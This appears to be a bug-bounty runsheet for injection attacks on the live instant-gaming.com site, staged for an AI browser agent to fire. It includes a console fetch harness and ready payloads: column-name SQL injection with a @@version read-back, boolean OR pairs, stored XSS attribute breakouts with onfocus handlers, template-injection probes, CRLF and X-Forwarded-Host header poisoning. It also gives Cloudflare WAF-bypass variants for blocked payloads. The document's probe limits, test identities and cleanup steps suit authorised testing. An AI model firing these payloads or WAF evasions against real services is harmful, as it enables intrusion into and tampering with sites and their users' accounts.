# Runsheet: server-side injection, untested inputs (2026-12-15)

STATUS: **STAGED. Nothing fired.** Desk-built by `hunter:injection` from the authed-crawl outputs
(`recon/authed-crawl-2026-12-15/out-*`), bundles `ig-igv2-js-en-account.2a2594f42d66.js`,
`-partnership.716900d18aad.js`, `-history*.js`, `-payment.1b3f1dc78017.js`, `-user_profile.39069702e362.js`, and the
settings HTML `out-20261215T144636Z-c/bodies/html/www.instant-gaming.com_en_settings_.67225c19deaf.html`.
Operator fires rung by rung in Chrome (Claude-in-Chrome / CDP window of the named identity). Stop at each oracle.

Classes: SQLi, SSTI, stored XSS in server-rendered HTML, CSTI (Vue `%%` delimiters), header/CRLF injection,
CSV/formula, array/type juggling. Benign markers only (`IGQA…`, `49`, DOM `data-igqa*` attributes, `console.log`).

## 0. Floor and setup (read before any fire)

- Scope: every request is to `www.instant-gaming.com` (in `live.json` `in_scope`). No other host is touched.
  Mail is read from the operator's own mail.tm boxes (`tools/mailtm.py`), not from the target.
- `live.json` has no `rules.poc_limits` and no `rules.required_request_header`. The limits below come from the task:
  at most about 6 probes per parameter, no sleep over 3 s, at most 1 time pair per parameter, no stacked queries,
  no extraction beyond one version banner.
- `live.json` still says `proxy_required_for_authenticated_traffic: true`, but MEMORY (`browser-burp-routing`) records
  that Burp was dropped on 2026-12-15 and Chrome-direct is the routing. Operator: confirm which one applies before firing.
- Identities: **D** `gamer-26e8c53` (uid 33301295, throwaway) takes every write. **A** `gamer-e92adsdef4` (uid 33296479) is
  used only for reads of its own order (ST-01) and its own cart if D is unavailable. **B** `ladnnin` (uid 29394237) is
  read-only: it views D's public profile (SL-01 cross-user oracle) and runs partner filter reads (PT-01, needs operator OK).
- Before you start, record D's current values from `/en/settings/` (personal-data block, social links, nickname, newsletter,
  currency). The crawl shows firstname `Igqa`, lastname `Commenter`, address/city/zipcode `-`, country `EG`,
  birthdate `1/1/90`, social links empty. Every ladder ends by restoring them.
- CF WAF: a CF 403 block page (`server: cloudflare`, ~5.6 KB "Sorry, you have been blocked", no app JSON) means
  **blocked-by-control**, not refuted. Do not retry the same payload. Use the `on_block` variant, or stop.
- Session: PHPSESSID is CF-IP-bound and rotates. If a POST returns `csrf_error:true`, reload the page (fresh `usid`) and
  re-fire the same rung once.

### Harness (paste once into the DevTools console of the tab named in each lead)

```js
// POST form-encoded to a same-origin path; fields = array of [key,value] pairs (keeps order, allows k[] repeats)
window.igqa = async (path, fields, opts = {}) => {
  const usid = document.querySelector('meta[name="ig-usid"]').content;
  const body = new URLSearchParams();
  for (const [k, v] of fields) body.append(k, v);
  if (!opts.noUsid) body.append('usid', usid);
  const t0 = performance.now();
  const r = await fetch(path, { method: 'POST', credentials: 'include',
    headers: { 'Content-Type': 'application/x-www-form-urlencoded; charset=UTF-8',
               'X-Requested-With': 'XMLHttpRequest', ...(opts.headers || {}) }, body });
  const txt = await r.text();
  const out = { status: r.status, ms: Math.round(performance.now() - t0), len: txt.length,
                ct: r.headers.get('content-type'), body: txt.slice(0, 800) };
  console.log('[IGQA]', path, JSON.stringify(fields), out); return out;
};
// GET a page and print the RAW html window after an anchor regex (raw = entities NOT decoded)
window.igqaRead = async (path, anchorRe, win = 600) => {
  const h = await (await fetch(path, { credentials: 'include' })).text();
  const i = h.search(anchorRe);
  const s = i < 0 ? '(anchor not found)' : h.slice(i, i + win);
  console.log('[IGQA-READ]', path, anchorRe, s); return { len: h.length, s };
};
```

Save every console output line plus a HAR of the window to `evidence/injection-2026-12-15/<lead-id>/`.

---

## Ranked short list

| # | Lead | Identity | Request | Oracle (decided before firing) |
|---|---|---|---|---|
| 1 | SL-01 social links render (`ea_app_url`, `discord_url`) | D writes, B views | POST `/en/settings/` `process=update_social_links` | raw `"` (not `&quot;`) in the tooltip/href attribute on D's settings + public profile, then `[data-igqa]` element in B's DOM |
| 2 | FLD-01 `edit_user_data` `field` (column-name SQLi) | D | POST `/en/settings/` `process=edit_user_data&field=…` | response/read-back differs from the invalid-field control, then a column-list write lands (`lastname=IGQAinj1`) |
| 3 | ST-01 `update_status` `current_statuses` (IN-list?) | A (own order) | POST `/en/my-orders/{id}/` `process=update_status` | `current_statuses=99,<CUR>` returns `has_update:false`, where a scalar returns `true` |
| 4 | VAL-01 `edit_user_data` value render (SSTI/CSTI/XSS) | D | POST `/en/settings/` `field=firstname&value=…` | `49` in raw HTML (SSTI) or in live DOM only (CSTI `%%`), or a raw `"` in `data-user="…"` |
| 5 | EM-01 firstname/nickname in mail templates (SSTI) | D + operator mailbox | edit_user_data, then one transactional mail | `49` or raw `<b>` in D's own mail HTML |
| 6 | HH-01 `X-Forwarded-Host` in mail links | D + operator types password | POST `/en/settings/` `process=changeemail` + header | the link host in the confirmation mail is `igqa-xfh.example` |
| 7 | PT-01 partner `selectedTimeFilter` / `timeParam` + CSV columns | B (read-only, operator OK) | POST `/en/partnership/` `process=setTimeParamToGet…Filtered` | `monthly'` differs from the `zzqq` control (500 or shape change) |
| 8 | CR-01 CRLF in `?currency=` (Set-Cookie path, Wizaly cookie amplifier) | D | GET `/en/?currency=USD%0d%0aX-IGQA-CRLF:%201` | `X-IGQA-CRLF` response header, or a split Set-Cookie |
| 9 | NS-01 `update_news_settings` `name`/`isChecked` | D | POST `/en/settings/` | quote variant differs from the invalid control |
| 10 | GG-01 `getUserGames` `page` | A session, B's public profile | POST `/en/user/{B_HANDLE}` | `page=2-1` returns page-1 html (arithmetic evaluated) |
| 11 | NUM-01 `cartAdd` `productId` / `addToWishlist` `prod_id` juggling | D | POST product page `/en/{token}/` | non-JSON 500 / PHP error / accepted array |

---

## SL-01: social links render on the public profile (top lead)

- **Surface**: `#ig-profile-sociallinks-editor` (settings HTML L4426-4530) submits `$this.serialize()` to `/en/settings/`:
  `steam_url, uplay_url, ea_app_url, youtube_url, twitch_url, discord_url, process=update_social_links, usid`
  (account bundle L13). Response `{success}` or `{errors:[{networkName}]}`.
- **Render**: profile card anchors `a.ig-profile-sociallink[data-key=…]` (settings HTML L4151-4230, the same partial is on
  `/en/user/<handle>`). `ea-app` and `discord` carry `hint--top` tooltip classes, so the value is likely printed into a
  tooltip **attribute** (`aria-label`/`data-hint`), not an `href`. That would explain why the sibling's
  `javascript:ZZJSqq` never executed.
- **History**: sibling `~/Targets/instant-gaming.com/notes.md:381-399` (finding-11): `ea_app_url` stores `javascript:ZZJSqq` and
  `ZZEAq"x<u>q` **verbatim**. The render was **never read** because the profile was CF-challenged to curl. It was graded
  "likely encoded, LOW/INFO" on inference only. **New evidence**: the Chrome session passes the CF challenge, so the raw
  render can now be read. Not in the com2 journal.
- **Tab**: D on `https://www.instant-gaming.com/en/settings/`. Paste the harness.
- **Helper**: send all six fields every time, with only one of them changed:

```js
const SL = (over) => [['steam_url',''],['uplay_url',''],['ea_app_url',''],['youtube_url',''],['twitch_url',''],['discord_url',''],
                      ['process','update_social_links']].map(([k,v]) => [k, k in over ? over[k] : v]);
const SLread = () => igqaRead('/en/settings/', /data-key="ea_app_url"/, 700)
                .then(() => igqaRead('/en/settings/', /data-key="discord_url"/, 700));
```

| Rung | Variable (ea_app_url unless stated) | Fire | Oracle | Stop / next |
|---|---|---|---|---|
| SL-B | `IGQAea01` | `await igqa('/en/settings/', SL({ea_app_url:'IGQAea01'})); await SLread()` | `success:true`. The raw window shows **where** `IGQAea01` lands (href? aria-label? data-hint? text?). Record the context. | Value not rendered anywhere → read `/en/user/gamer-26e8c53` the same way. Still absent → STOP (no sink). |
| SL-C | `IGQAea02"q'<u>q` | same, value swapped | Raw window: `&quot;` / `&#039;` / `&lt;u&gt;` = encoded → **REFUTED** for ea_app. A raw `"` inside the attribute = breakout possible. `<u>` stripped = strip_tags (nickname pattern). | Encoded → run SL-C2, then cleanup, STOP. |
| SL-C2 | `discord_url` = `IGQAdc02"q'<u>q` (ea_app_url back to empty) | `SL({discord_url:'IGQAdc02"q\'<u>q'})` | as SL-C, on the discord anchor | Encoded on both → refuted, cleanup. |
| SL-R1 | `IGQA" data-igqa="sl1` (only if SL-C raw) | `SL({ea_app_url:'IGQA" data-igqa="sl1'})` | (a) D's settings DOM: `document.querySelector('[data-igqa="sl1"]')` not null after reload. (b) **Cross-user**: B opens `https://www.instant-gaming.com/en/user/gamer-26e8c53` and runs the same querySelector, which is not null. That proves stored HTML-attribute injection rendered to another user. | (b) null but (a) set → self-only render; record and stop at R1. |
| SL-R2 | `IGQA" autofocus tabindex="1" onfocus="this.dataset.igqax=1` (no parentheses, so no CF `(` token) | same | B on D's profile: `document.querySelector('[data-igqax="1"]')` not null with no click = script execution in the viewer's context | CF 403 → on_block. Exec proven → STOP climbing (ceiling reached; the validator rates it). |
| SL-R3 | only if SL-B showed an `href` context: `javascript:document.body.dataset.igqa=1` (no parentheses) | same | B clicks the EA icon on D's profile, then `document.body.dataset.igqa==='1'` | Scheme rejected → note it and stop. |
| SL-X | cleanup | `await igqa('/en/settings/', SL({})); await SLread()` | all six empty, anchors carry the `empty` class again | must run after the last rung fired |

- **Probes**: ea_app_url ≤5, discord_url ≤2.
- **on_block**: CF 403 on the R2 save means the keyword WAF fires on `onfocus=`. Next single-variable experiment (T-0016
  pattern): `onfocus` → `onfocusin`. Then encode the handler body only, `this&#46;dataset&#46;igqax=1` (the browser
  decodes entities inside the attribute before evaluating it). One variant per reason. If both are blocked, log
  blocked-by-control and stop. If the app returns `errors[{networkName:"ea_app"}]` for `"`, the server validates the
  charset. That is refuted at input, so try discord_url (SL-C2) and stop.
- **Not this class**: SSRF via social links (sibling notes.md:1471: render is client-side, source shows no server fetch).

## FLD-01: `edit_user_data` `field` is a column name

- **Surface**: account bundle L8: `{process:'edit_user_data', field:db_field, value:new_val, usid}`, `db_field` from `data-field`
  (firstname/lastname/address/city/zipcode/birthdate, settings HTML L6858-7114). The client chooses the column identifier.
  Identifiers cannot be bound, so the only defences are an allowlist or quoting.
- **History**: mass-assign only. com2 notes.md:97; sibling notes.md:329-334, 3143-3151 (allowlist; **the success message lies**:
  invalid fields also say "User updated"). Sibling notes.md:1444-1447 and 1461-1462 name this explicitly as "the single
  distinct untested SQLi mechanism". No SQLi probe was ever sent.
- **Oracle rule**: the response text is **not** an oracle (it lies). Oracles are (1) status/length/body differences against
  the invalid-field control C0, and (2) **read-back** of `data-user` on `/en/settings/`.
- **Tab**: D on `/en/settings/`. Read helper:

```js
const PD = () => igqaRead('/en/settings/', /data-field="firstname"/, 2200); // covers firstname+lastname blocks
```

| Rung | `field` | `value` | Oracle | Stop / next |
|---|---|---|---|---|
| FLD-B | `lastname` | `IGQAln1` | read-back lastname `data-user="IGQAln1"` (positive control for the write path + read-back) | not persisted → harness broken, fix before going on |
| FLD-C0 | `zzqqcol` | `IGQAzz` | record status/len/body (expected: the lying "User updated" 200). Read-back unchanged. | n/a (control) |
| FLD-C1 | ``lastname` `` (trailing backtick) | `IGQAln2` | **Alive** if status/len/body differ from C0 (500, empty 200, PHP/PDO text), or if lastname becomes `IGQAln2` (field trimmed/normalised rather than allowlisted). **Refuted** if byte-identical to C0 and lastname unchanged (allowlist runs before SQL). | Refuted → FLD-J, then cleanup, STOP |
| FLD-J | `field[]=lastname` (array) | `IGQAarr` | PHP TypeError/notice or a 500 page leaking a path = error disclosure (separate Info). Read-back. | record, continue only if C1 alive |
| FLD-R1 | ``lastname`='IGQAinj1',`firstname`` | `IGQAfn2` | read-back **lastname=`IGQAinj1` AND firstname=`IGQAfn2`** = column-list injection proven on D's own row (benign write, no extraction) | If C1 suggests the app does not wrap identifiers in backticks, use the unquoted variant `lastname='IGQAinj1',firstname` (counts as the same rung, 1 extra probe max) |
| FLD-R2 | ``lastname`=@@version,`firstname`` | `IGQAfn3` | read-back lastname = a MySQL version string. **One banner, then STOP.** | CF 403 on `@@version` → `@@innodb_version`, once |
| FLD-X | cleanup: `lastname`=`Commenter`, `firstname`=`Igqa` (two requests) | | read-back matches the pre-fire snapshot | always |

- **Fire form**: `await igqa('/en/settings/', [['process','edit_user_data'],['field','lastname`'],['value','IGQAln2']]); await PD()`
- **Probes**: field ≤6 (B, C0, C1, J, R1, R2).
- **Time pair**: not staged. The write oracle is stronger, and CF 403s `SLEEP` at the edge (notes.md:117, journal #15).
- **on_block**: a CF 403 on the backtick means a keyword rule hit the request. Next experiment: replace the backtick with
  `lastname/**/` (the comment form, also an identifier-context breaker). If that is also blocked, log blocked-by-control.

## ST-01: `update_status` `current_statuses`, plural name, possible IN-list

- **Surface**: `history.4b3c6b642af3.js:9`, `historyDetails.5ef5cf3cb759.js:47`, `payment.1b3f1dc78017.js:20,28`:
  POST `<orders>/<order_id>/` `{process:'update_status', current_statuses:String(order.status), usid}` →
  `{has_update, …order}`. The value is a status the client sends for comparison. The plural name suggests `status NOT IN (…)`.
- **History**: journal #69 and #71 cover **IDOR** (path-scoped; body order_id ignored; status read-only). Sibling notes.md:1411-1412
  calls it "int `current_statuses` → int-cast class" by inference. **No list or quote probe was ever sent.**
- **Tab**: A on `/en/my-orders/{{A_ORDER_ID}}/` (A's own order, e.g. 190338557 or 190338592). `{{CUR}}` = that order's current
  status from the ST-B response or `window` order data.

| Rung | `current_statuses` | Oracle | Stop / next |
|---|---|---|---|
| ST-B | `{{CUR}}` | `has_update:false` | if `true`, CUR is wrong, re-read |
| ST-C | `99` | `has_update:true` (control: a different value flips it) | if still `false` → no oracle, STOP |
| ST-1 | `99,{{CUR}}` | **Discriminator.** Scalar (int-cast→99, or string compare) → `true`. SQL list `NOT IN (99,CUR)` → **`false`** = lead alive. | `true` → REFUTED, run ST-J then STOP |
| ST-J | `current_statuses[]={{CUR}}&current_statuses[]=99` | `false` = server handles arrays as a set (benign), `true`/500 = scalar. Record only. | n/a |
| ST-2 | `{{CUR}}) OR (2>1` | `has_update:true` | only if ST-1 was `false` |
| ST-3 | `{{CUR}}) OR (2>3` | `has_update:false`. **The ST-2 vs ST-3 boolean pair = SQLi proven. STOP**: no bit extraction, no version loop. | CF 403 → on_block |

- **Fire form**: `await igqa(location.pathname, [['process','update_status'],['current_statuses','99,' + CUR]])`
- **Probes**: ≤6. Read-only verb (status stayed 6 in journal #71).
- **on_block**: if CF blocks `) OR (`, swap the operator to `) || (2>1` (MySQL `||` = OR unless PIPES_AS_CONCAT). One variant.

## VAL-01: `edit_user_data` value render (server SSTI / Vue-`%%` CSTI / attribute XSS)

- **Surface**: the same verb as FLD-01, `field=firstname`. Server render: settings HTML L6863
  `<div class="ig-display-inline ig-account-data" data-user="Igqa">Igqa</div>`, which is Smarty output in an **attribute** plus
  text. The page also mounts Vue with **`%%` delimiters** (`%% fullName %%` at B settings HTML L484). If the block sits
  inside a Vue root, a stored `%%7*7%%` would be compiled client-side.
- **History**: nickname is strip_tags + encoded, `{7*7}` literal (journal #38). The nickname gets a ZWSP inserted into `%%`
  (sibling notes.md:83-85, 1605). The value render of the edit_user_data fields was **never probed**. The sibling only checked
  that `birthdate` persisted.
- **Tab**: D on `/en/settings/`, helper `PD()` from FLD-01. **Fire FLD-01 first. If FLD-R1 lands, VAL is moot as SQLi.**

| Rung | firstname `value` | Oracle | Stop / next |
|---|---|---|---|
| VAL-B | `IGQAv0` | read-back `data-user="IGQAv0"` + text | n/a |
| VAL-1 | `IGQAv1"q'<b>q</b>` | raw window: `&quot;`/`&#039;`/`&lt;b&gt;` = encoded (XSS refuted). `<b>` gone = strip. **raw `"` in `data-user=`** = attribute breakout → VAL-4 | rejected by the server → note the validation rule |
| VAL-2 | `IGQAv2{{7*7}}${7*7}#{7*7}{7*7}<%= 7*7 %>Z` | **raw HTML** contains `49` → server-side template evaluation (then split one engine per probe to attribute it). All literal → no SSTI on this render. | `49` seen → STOP climbing, re-fire the single-engine split only (≤2 probes) |
| VAL-3 | `IGQAv3%%7*7%%Z` | raw HTML: are there ZWSP bytes (`​`/`‌`) between the `%`? Live DOM: `document.querySelector('[data-field=firstname] .ig-account-data').textContent.includes('IGQAv349Z')` → **CSTI** (client-side, stored, self-view). | ZWSP present → filter shared with nickname, refuted |
| VAL-4 | `IGQAv4" data-igqa="v4` (only if VAL-1 raw) | `document.querySelector('[data-igqa="v4"]')` not null after reload | self-only page → record, and check EM-01 for a cross-user render |
| VAL-X | cleanup `firstname=Igqa` | read-back | always |

- **Probes**: ≤5 + cleanup. Ceiling note: `/en/settings/` is private, so any positive here is self-render. Cross-user reach has
  to come from another render of the same column (EM-01 mail, partner invoice identity, ACP).

## EM-01: firstname/nickname interpolated into transactional mail (server SSTI)

- **Why**: mail bodies are rendered server-side (PHP/Smarty, Mailgun `email.n.instant-gaming.com`). A stored profile string
  concatenated into a template source is the classic stored-SSTI path. The page renders are already shown to escape
  (journal #38), but the mail path is untested in both workspaces.
- **EM-0 (desk, zero target traffic)**: operator runs `tools/mailtm.py` on D's box (`D-commenter`). Open the existing
  "Your password was modified" mail (journal #84) and list which user fields it prints (firstname? nickname? email?).
  **None printed → drop EM-01.**
- **Trigger choice** (least invasive first; the operator confirms which one sends mail):
  (a) `activate_newsletter` `status` 0 then 1 (account bundle L11), only if it sends a welcome/confirm mail.
  (b) `changeemail` to `E-spare` with the operator typing D's current password. Do not click the confirmation link.
  Cleanup: if the email switched immediately, switch it back.

| Rung | State changed | Oracle (D's mail HTML via mailtm.py) |
|---|---|---|
| EM-B | none (clean firstname/nickname) + trigger | baseline mail. Note where the field prints. |
| EM-1 | firstname = `IGQAm{{7*7}}${7*7}{7*7}<b>m</b>` (edit_user_data), then the same trigger | `IGQAm49…` = server SSTI in the mail template; raw `<b>m</b>` = HTML injection in mail (Low); all literal/encoded → refuted |
| EM-2 | only if nickname prints and firstname does not: nickname = `IGQAn{7*7}{{7*7}}` (update_nickname) | as above |
| EM-X | restore firstname `Igqa`, nickname `gamer-26e8c53`, newsletter/email state | read-back |

- **Stop**: one `49` = proof. Do not climb to `{$smarty.version}`/`{php}`; the validator decides, and the ceiling ladder needs
  a separate operator OK. Probes: ≤3 mails.

## HH-01: `X-Forwarded-Host` into links in mail (header injection, predictor for the reset path)

- **History**: page canonical/og/Location ignore XFH, XFS, Forwarded, X-Original-Host (sibling notes.md:1231-1236, 889-894).
  **Mail links were never tested.** The reset-mail variant is staged as Tier-2 in `execution/next-pass-plan-2026-12-15.md:28`
  (reCAPTCHA-gated). `changeemail` has no reCAPTCHA, so it is a cheap predictor that shares the mailer URL builder.
- **Tab**: D on `/en/settings/`. **Operator types D's password into the snippet; Claude never holds it.**
  `X-Forwarded-Host` is not a fetch-forbidden header, so it can be set in-page.

| Rung | Change | Fire | Oracle |
|---|---|---|---|
| HH-B | none | `igqa('/en/settings/', [['process','changeemail'],['newemail',E],['newemail2',E],['oldpassword',PW]])` | confirmation mail link host = `www.instant-gaming.com` |
| HH-1 | `+ X-Forwarded-Host: igqa-xfh.example` | same + `{headers:{'X-Forwarded-Host':'igqa-xfh.example'}}` | the link host in the mail is `igqa-xfh.example` → host-header poisoning in mail links. Never click the links. |
| HH-2 | on HH-1 negative: `Forwarded: host=igqa-xfh.example` | | same |
| HH-X | cancel/revert the pending email change; verify D's email in settings | | D email unchanged |

- **Probes**: ≤3 changeemail calls (each sends one mail to the operator's own E-spare box). Ceiling note: changeemail is
  self-initiated, so a positive is a **predictor**. Impact lives in the reset path (9b), which stays operator-gated.

## PT-01: partner time filters + clicks CSV export

- **Surface**: `partnership.716900d18aad.js:25-26` POST `/en/partnership/`
  `{process: setTimeParamToGetLastSalesFiltered | setTimeParamToGetGeneratedVisitsFiltered | setTimeParamToGetGeneratedClicksFiltered,
  selectedTimeFilter, usid}` (default `'monthly'`, L19). Plus GET `?process=downloadGeneratedClicksFiltered&timeParam=<filter>` (L21,
  the CSV export). Time filters often map to `INTERVAL` SQL fragments.
- **History**: sibling notes.md:1415-1417 lists the "date filters" as residual, partner-gated, untested. A is INACTIVE and
  partner verbs are authz-enforced for non-partners (sibling notes.md:1396). **Only B can reach them.**
- **⚠ Operator OK required**: B is the operator's real funded partner. These are read/filter verbs (they may store a UI
  preference in the session). No write to B's data. Restore `monthly`.
- **Tab**: B on `/en/partnership/`.

| Rung | Variable | Oracle | Stop |
|---|---|---|---|
| PT-B | `setTimeParamToGetGeneratedClicksFiltered`, `monthly` | `{success:true, filteredGeneratedClicks:…}` | n/a |
| PT-C0 | `zzqq` | error/default shape (control) | n/a |
| PT-1 | `monthly'` | byte-identical to C0 → allowlist → **REFUTED, STOP**. A 500 or a different body → alive. | |
| PT-2/3 | `monthly' AND '1'='1` / `monthly' AND '1'='2` | pair differs (true ≈ B, false ≈ empty) → SQLi. **STOP at the pair.** | CF 403 → blocked-by-control |
| CSV-0 | GET `/en/partnership/?process=downloadGeneratedClicksFiltered&timeParam=monthly` (operator opens it; B's own export) | **desk**: list the columns. Does any column carry attacker-supplied free text (referrer, landing URL, UA, r_ref)? None → CSV/formula lead **dead**. | |
| CSV-1 | `timeParam=monthly'` | same allowlist test as PT-1 (1 probe) | |

- **CSV/formula plant** (unfired_precondition): only if CSV-0 shows a free-text column. Planting needs one click attributed
  to B's referral code (writes into B's real stats) → separate operator approval. Benign cell `=1+48`. Honest ceiling: the
  consumer is the partner themself (self), unless IG staff consume the same export.

## CR-01: CRLF in `?currency=` (Set-Cookie influence, amplified by the Wizaly cookie eval)

- **Why rank it at all**: sibling finding-42 (notes.md:3118-3124): **any cookie-write primitive on `*.instant-gaming.com`
  escalates to JS exec on www** (Wizaly `wzup`/`wzvp`). The sibling tested CRLF on `?redirect`, `?lang` and `?setcurrency`
  (notes.md:1567). The live param is `?currency=` (search HTML L5817), which was not tested. Prior is low: PHP `header()`
  rejects CR/LF natively.
- **How**: the operator pastes the URL into D's address bar and reads DevTools → Network → response headers (fetch() cannot
  read `Set-Cookie`). State change: D's session currency, so restore USD.

| Rung | URL | Oracle |
|---|---|---|
| CR-B | `https://www.instant-gaming.com/en/?currency=USD` | record Set-Cookie names/values (`ig_currency`?) and any Location |
| CR-1 | `https://www.instant-gaming.com/en/?currency=USD%0d%0aX-IGQA-CRLF:%201` | `X-IGQA-CRLF: 1` response header, or a second Set-Cookie line → CRLF proven. Stop. |
| CR-2 | `…?currency=USD%0aX-IGQA-CRLF:%201` (LF only) | same |
| CR-X | `…/en/?currency=USD` | currency restored |

- **Probes**: ≤3. on_block: a CF 400/403 on `%0d%0a` is edge-normalised, so log blocked-by-control and stop. Do not try
  overlong UTF-8 tricks; they do not apply to PHP.

## NS-01: `update_news_settings` `name` / `isChecked` (dormant verb)

- **Surface**: account bundle L11 `{process:'update_news_settings', usid, name:$this.attr('name'), isChecked}`. **No
  `.communication-news` inputs exist in any captured settings HTML** (0 hits). The handler may still be live. Untested in both workspaces.
- **Tab**: D on `/en/settings/`.

| Rung | Fields | Oracle |
|---|---|---|
| NS-0 | `name=zzqq&isChecked=true` | response shape (JSON success/false? HTML page = verb not dispatched → STOP, dead) |
| NS-1 | `name=zzqq'&isChecked=true` | differs from NS-0 (500/empty/PHP text) → alive. Identical → allowlist → STOP. |
| NS-2 | `name=zzqq&isChecked=zzqq'` | same comparison |

- Probes ≤3. No cleanup needed unless NS-0 shows a success write. In that case resend `isChecked=false` for the same name.

## GG-01: `getUserGames` `page`

- **Surface**: `user_profile.39069702e362.js:2` POST `location.pathname` `{process:'getUserGames', page, usid}` → `{success, html}`.
- **History**: listed in runsheet-authed-pack (hide_games, IDOR angle, BLOCKED). **No injection probe.** Sibling int-casts
  every numeric (notes.md:1414): low prior.
- **Tab**: A (or B) on `https://www.instant-gaming.com/en/user/{{B_HANDLE}}` (B = operator-owned, owns games; read-only).
  If B's list fits on one page, `page=1` is the only populated page. The oracle still discriminates.

| Rung | `page` | Oracle |
|---|---|---|
| GG-B | `1` | html (record len + first prod ids) |
| GG-C | `2` | html (expected: empty or the next page) |
| GG-1 | `2-1` | equals GG-B (arithmetic evaluated = SQL numeric context) vs equals GG-C (int-cast "2-1"→2) |
| GG-J | `page[]=1` | 500/PHP error vs clean |

- Probes ≤4. A GG-1 equal to GG-B is the only "alive" signal. In that case stop and escalate to the orchestrator with no
  further probes.

## NUM-01: numeric-id type juggling (cart / wishlist)

- **History**: quantity is int-clamped (notes.md:95, 120). productId/prod_id were "covered indirectly, not directly verb-probed"
  (notes.md:120).
- **Tab**: D on product page `https://www.instant-gaming.com/en/3306-…/` (the page that carries the `cartAdd` / `action2` form).

| Rung | Request | Oracle |
|---|---|---|
| NUM-B | `process=cartAdd&productId=3306&addedAt=&isFromWishlist=0&recomputeRecommendedItems=false` | JSON success, item in cart |
| NUM-1 | `productId=3306'` | identical to B (int-cast) vs error/500 |
| NUM-J | `productId[]=3306` | PHP TypeError/500/stack text → error-disclosure Info. Clean JSON → refuted |
| NUM-W | `action2=addToWishlist&prod_id[]=3306` | same |
| NUM-X | `process=cartUpdateQuantity&productId=3306&quantity=0` (removes it; quantity 0 clamps to remove per notes.md:95) + remove from wishlist in the UI | cart and wishlist empty |

- Probes ≤4 + cleanup.

---

## Covered already: not re-staged (source lines)

| Param / surface | Disposition | Source |
|---|---|---|
| www search `q` / `query` (SQLi, SSTI, reflection) | refuted | com2 notes.md:116-117; sibling notes.md:1404-1406, 1423, 1558-1566 |
| www search `sort_by` | refuted (Algolia replica) | sibling notes.md:1407-1408, 1424 |
| www search filter params → search API typed fields (`searchEngineConfig.typedFields`, search HTML L385) | refuted at the API (facet allowlist, value validation, backtick → `name: invalid value`) | journal #54 (S0-S9); `evidence/do-all-2026-12-13/search/S5c,S8,S9` |
| `window.searchUrlParams` JS-string reflection | same json_encode path as `query` (`"`→`\"`, `/`→`\/`) | sibling notes.md:1561-1565 |
| `update_nickname` nickname (SQLi, XSS, SSTI on profile) | refuted | notes.md:99, 118; journal #38 |
| `prelogin` email | no oracle (uniform nonce) | notes.md:119 |
| `change_rname` rname | format-validated (`<b>` rejected), uniqueness parameterised | notes.md:145-146; journal #4, #6 |
| `update_profile_settings` `setting` | strict allowlist (12 names rejected) | journal #7; notes.md:154 |
| `update_communication_settings` `settings[<key>]` | key allowlist; unknown key rejects the whole request (a quoted key is just another unknown key) | notes.md:94; sibling notes.md:1341 |
| `update_wishlist_settings` `settings[<key>]` | allowlist | sibling notes.md:3156-3158 |
| `update_wishlist_display` `sort` | allowlist ("Invalid display") | journal #70 |
| `edit_user_data` mass-assign (field allowlist) | refuted for mass-assign only. **SQLi/render NOT covered → FLD-01, VAL-01** | notes.md:97; sibling notes.md:329-334, 3143-3151 |
| `saveBillingAddress` fullname/address (SSTI storage, JSON echo, settings `jsonAddresses` hydration, invoice) | storage verbatim + encoded echo; invoice prints literally / order-time snapshot | sibling notes.md:3160-3166; journal #82, #85; B settings HTML L4238 (`{7*7}`, `{{alert(0)}}` already stored, inert) |
| blog comments `content`, ids, vote, reaction | SQLi/type/verb refuted; XSS desk-refuted (igSanitizeHtml) | journal #67, #79 (T1-5) |
| news `/en/api/articles/search` query/page/route/action | refuted by name (SQLi/SSTI/NoSQL/Lucene) | journal #13, #15, #16, #17 |
| search.instant-gaming.com params | hardened (allowlists) | journal #54 |
| clutch `/v1/invitations/*`, `/v1/games/search` | refuted (clutch now CF-blocked for our source) | journal #39, #40, #46, #48 |
| `getDataLayer` `r_ref` / `igr` | reflection refuted; igr concat = impact nil | sibling notes.md:1791-1792, 1915-1940 |
| headers XFH/XFS/Forwarded/Accept-Language/locale cookies on **pages** | no reflection/poison | sibling notes.md:1231-1236, 889-894 |
| headers XFF/X-Real-IP/True-Client-IP/Referer/UA, cookies `ig_location`/`ig_currency` (SQLi time) | refuted | sibling notes.md:1425, 1431 |
| CRLF on `?redirect`, `/login?redirect`, `?lang`, `?setcurrency` | refuted | sibling notes.md:1567 |
| redeem `giftcode` | parameterised (time-based, browser) | sibling notes.md:1453-1459 |
| `cartUpdateQuantity` quantity | int-clamped | notes.md:95, 120 |
| giveaway partner-code path segment | canonical DB code reprinted, suffix not reflected | journal #54 (G1) |
| `/api/download-tokens` `url` | SSRF refuted, url validated | journal #28 |
| avatar upload filename/content | GD re-encode, server-named | sibling notes.md:372-375 (finding-10) |
| `report` `type`/`id` | int id, fixed-string messages | sibling notes.md:353-358 |
| `update_status` order_id (path/body) | IDOR refuted. **`current_statuses` NOT covered → ST-01** | journal #69, #71 |

## Dropped (floor / out of class)

| Input | Why |
|---|---|
| `user_report` `message` (POST `/en/user/feedback`, main bundle L450) | public site feedback / staff-facing submission. Floor: no public reviews, no outward-facing messages |
| product review `review`, `review_goods[]`, `review_bads[]`, `note_global` | floor: no public reviews |
| support form `post`, `attachment`, … | floor: no support tickets (bug-bounty intake channel) |
| `partner_register` form (firstname/lastname/address/zipcode/city) | enrols D as a partner = staff-reviewed application, writes invoice identity. Operator decision (journal #70 "not fired") |
| `pay` fields (`fullname`, `address`, `holderName`, `pi`, …) | floor: nothing touching payments |
| `login` email/password SQLi | a reCAPTCHA token per probe + brute-force adjacency; prelogin twin has no oracle |
| `lostpassword` / `newpassword` `hash`, `user_id` | reCAPTCHA-gated; owned by next-pass-plan 9b |
| blind XSS of billing/profile strings into the staff ACP | unobservable without an OOB callback from staff browsers. Floor: no exfil-style probes |
| partner invoice identity render (edit_user_data columns = partner invoice identity) | partner invoices are stored S3 PDFs generated at payout time (journal #79, #80). Injection needs a new funded payout (money) |
| social-links server-side fetch (SSRF) | different class; sibling source-refuted (notes.md:1471) |
| `registerFromGoogle` `access_token` | SSO lane (runsheet-news-sso / M2-M3 card) |

## Write-back (after firing)

Per fired lead, add one line to `hunt-memory/journal.jsonl` (disposition confirmed / refuted / blocked-by-control /
unreached + evidence path) and one line to `notes.md`. The arsenal T-0016 `## Live results` gets a row only if the SL-01 on_block
variant is actually fired.
